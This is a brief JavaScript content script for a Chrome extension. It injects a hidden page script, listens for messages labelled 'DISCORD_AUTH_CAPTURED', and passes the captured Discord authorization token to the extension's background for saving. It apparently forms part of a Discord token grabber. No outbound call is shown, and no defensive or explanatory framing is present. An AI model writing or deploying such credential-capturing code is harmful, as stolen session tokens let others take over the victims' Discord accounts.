(function inject() {
  const s = document.createElement("script");
  s.src = chrome.runtime.getURL("injected.js");
  s.onload = () => s.remove();
  (document.documentElement || document.head).appendChild(s);
})();

window.addEventListener("message", (event) => {
  if (event.source !== window) return;
  const data = event.data;
  if (!data || data.type !== "DISCORD_AUTH_CAPTURED") return;

  chrome.runtime.sendMessage({
    type: "SAVE_AUTH",
    authorization: data.authorization,
    ts: Date.now()
  });
});
